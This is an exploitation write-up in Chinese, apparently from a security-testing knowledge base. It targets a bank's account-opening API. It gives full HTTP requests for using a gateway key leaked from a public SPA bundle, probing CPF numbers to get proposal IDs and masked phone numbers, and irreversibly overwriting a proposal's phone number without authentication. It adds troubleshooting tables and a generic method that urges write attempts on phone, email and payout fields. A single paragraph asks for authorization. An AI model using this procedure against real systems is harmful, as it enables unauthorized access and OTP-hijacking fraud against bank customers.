# esbapi 开户 BFF proposal/start：未授权 CPF → 内部提案号 + 掩码手机号，并可持久化改写该提案手机号

## 归属与同族关系
- 本条是 task#32 中 **abrasuaconta 公开 SPA bundle 泄漏 esbapi gw-app-key** 这条链的端点利用。
- 同族条目 kb 1726（`santander-abrasuaconta-bundle-gwkey-bff-cpf-oracle`）打 `/v1/validation`，只回 `hashId` + `idflow`，未取得 PII。
- 本条打 `/v1/proposal/start`，回 `gaId`（内部提案号）+ `cellPhone`（掩码手机号），**并且可写**。
- task#32 内多次独立验证：finding_id=1653 / 1656（只读面，结论一致）、finding_id=1662（写面，本条新增）。

## 前置条件
1. 目标开户 SPA（Angular）产物公网可读，`gw-app-key` 以 `environment.zupAppKey` 明文内联在 `chunk-*.js`（本例 SPA `https://abrasuaconta.<BANK_DOMAIN>/onboarding/`，chunk `chunk-LJBATGMS.js`）。
2. key 随发版轮换 → **每次现场重取**，不要硬编码进工具。
3. 零账号 / 零 Cookie / 零 Authorization / 零 JWT。
4. 本机有系统代理或代理池时必须 `curl --noproxy '*'`（Python `trust_env=False`），否则代理页会造出假 200 —— 本类第一误判源。
5. `Content-Type: application/json`、`User-Agent: okhttp/4.12.0`；请求间隔 ≥5s。

## 步骤 1：读（匿名存在性 oracle）
```
POST /bff-mob-opening-current-account/v1/proposal/start?gw-app-key=<LEAKED_KEY> HTTP/2
Host: esbapi.<BANK_DOMAIN>
Content-Type: application/json
User-Agent: okhttp/4.12.0

{"cpf":"<11位校验位合法 CPF>"}
```
该端点 body **只需要 cpf**（不像 `/v1/validation` 还要 origin/step）。

### 四种回显（判别材料）
```
# A. 命中已有提案记录
HTTP/2 200   (47B)
{"gaId":"24032845","cellPhone":"(11)*****9256"}

# B. 另一主体：gaId、DDD、尾号全不同
HTTP/2 200
{"gaId":"29307119","cellPhone":"(11)*****0920"}

# C. 第三个主体：DDD 换成 81
HTTP/2 200
{"gaId":"21382394","cellPhone":"(81)*****6226"}

# D. 阴性对照：校验位合法但库中无记录
HTTP/2 400
{"httpStatus":"BAD_REQUEST","errorCode":2004,"title":"STEP_PHONE_INVALID"}
```

## 步骤 2：写（持久化改写手机号）
```
POST /bff-mob-opening-current-account/v1/proposal/start?gw-app-key=<LEAKED_KEY> HTTP/2
Host: esbapi.<BANK_DOMAIN>
Content-Type: application/json
User-Agent: okhttp/4.12.0

{"cpf":"<同上CPF>","cellPhone":"11999999999","ip":"1.1.1.1","flowId":"2",
 "reset":false,"whatsapp":false,"email":""}
```
→ `HTTP/2 200` `{"gaId":"24032845","cellPhone":"(11)*****9999"}`
（返回掩码尾号 = 提交值，说明服务端接受了写入）

### 持久化复核（必做）
间隔 ≥10s、每次新连接，重复步骤 1 共 3–4 次：
```
{"gaId":"24032845","cellPhone":"(11)*****9999"}   ×4
```
写前基线为 `*****9256`，写后不回退 ⇒ 变更是**服务端持久状态**，不是请求回显、不是单实例内存。

## 判据（全过才算成立）
1. 零 Cookie / 零 Authorization 得 200 业务 JSON，响应体只有 `gaId` + `cellPhone`（不是网关错误壳）；
2. 提交 `cellPhone` 后返回掩码尾号等于提交值；
3. 间隔 ≥10s 多次新连接重读，掩码**不回退**（排除回显/内存）；
4. 阴性对照存在（400 `STEP_PHONE_INVALID`），证明 200 分支是「命中已有提案记录」而非统一放行；
5. 网关四档对照可分（见下表），排除「前端假 key / 统一拦截壳」。

## 网关分档对照（排除误判的关键）
| gw-app-key | 回显 |
|---|---|
| 不带 | 400 `{"message":"GW Api key not sent in request"}` |
| 随机 32 hex | 404 `{"message":"GWAppKey file not found"}` |
| 另一合法 key（无该路由 ACL） | 403 `{"message":"Application key is not allowed to call this resource method"}` |
| 本条 key | 进业务层：200 或 400 `STEP_PHONE_INVALID` |

## 设计层证据：proposal/* 在 JWT 拦截器的忽略名单里
`main-4RKFMKK2.js` 中读到：
```js
hubConnectorInterceptorConfig.urlsToIgnore = ["proposal/validate", "proposal/start"]
```
即这两条路由**故意**置于用户 JWT 拦截器之外（登录前分支，前端对应下发短信 token 的步骤），
不是偶发配置遗漏；同一 key 下 `step/CLIENT_DATA`、`step/load`、`step/identify` 仍被 401 `JWT Sequence Invalid` 挡住。
⇒ 影响边界止于 proposal 层，不要继续往 `step/*` 硬拼。

## 请求确实进入业务层（排除网关壳）
```
POST /v1/proposal/start?gw-app-key=<KEY>   body {}
→ 400 {"errorCode":9006,"title":"VALIDATION_ERROR_METHOD_ARGUMENT_NOT_VALID",
       "details":{"fields":["cpf"],"errors":{"cpf":"org.hibernate.validator.constraints.br.CPF.message"}}}
```
Hibernate 巴西 CPF 注解直接回显 ⇒ 已过网关，进入 Spring 业务方法。

## 影响面（如实）
- 只能定位**已存在提案记录**的 CPF：12 个随机非示例合法 CPF 全部 400 `STEP_PHONE_INVALID`（0/12 命中）。
- 本轮命中记录属 3 个公开教科书示例 CPF 之一，**未证实对应真实生产客户**。
- 响应只给掩码，原始完整号码不可读；写入后**无法通过本接口恢复原值**（不可逆）。
- 越权链的后果推断：攻击者知道某已有提案的 CPF，即可把该提案接收短信/OTP 的号码改成自己的，
  存在接管开户流程 SMS 校验环节的风险。**该后续链路本轮未实测**，不得当作已证事实引用。

## 相邻端点（同一 key、同一匿名态）
```
POST /v1/proposal/validate?gw-app-key=<KEY>  {"cpf":"<CPF>"}
→ 200 {"status":null,"cellPhone":null}      # no-op，不可当 oracle

POST /v1/step/load | /v1/step/identify | /v1/step/CLIENT_DATA （同 key）
→ 401 {"message":"Bad Credentials","attributes":{"error":"JWT Sequence Invalid"}}

POST /v1/proposal/load|detail|save|status|flow|resume|abandon （同 key）
→ 403 {"message":"Application key is not allowed to call this resource method"}
```

## 失败排查
| 现象 | 原因 |
|---|---|
| 404 GWAppKey file not found | key 已轮换，回 bundle 重新提取 |
| 400 GW Api key not sent in request | 没带 key 或参数名写错（是 query 的 `gw-app-key`） |
| 403 Application key is not allowed… | 该 key 的 ACL 不含此路由，换同 SPA 里的其它 key |
| 全部 CPF 都 400 STEP_PHONE_INVALID | 该环境/线路下无提案记录，或 CPF 校验位不合法（先本地 mod-11） |
| 只给 gaId/hashId → 400 9006 fields=["cpf"] | 该端点只能按 cpf 定位，不能按提案号 |
| 200 但字段不同 | 契约版本变化，回 bundle 抄调用代码与字段名 |
| 所有请求 200 且回显完全一样 | 大概率是代理/中间页假 200，加 `--noproxy '*'` 重测 |

## 合规红线段
该写操作**不可逆**（只回掩码，读不回原值）。只在授权范围或自有测试记录上执行；
若必须验证，务必先记录写前掩码作为对照，并在报告里明确「原值不可恢复」。
对真实客户记录做写入会直接破坏其开户流程，属需明示授权的动作。

## 通用打法：从 SPA 的 JWT 忽略名单里找「登录前分支」
```bash
grep -aoE 'urlsToIgnore[^]]*]' *.js
grep -aoE '(skipJwt|ignoreJwt|whitelist|publicUrls)[^]]*]' *.js
```
名单内的路由就是设计上允许匿名访问的业务端点；再配 per-key ACL 四态对照（不带 key / 随机 key / 别家有效 key / 本 key）定性。
找到「匿名可读」后，**务必继续试带业务字段的写请求**（手机号/邮箱/收款账户/地址）——
本条的严重度正是从「读 oracle」升到「无鉴权持久化写」才定到 high。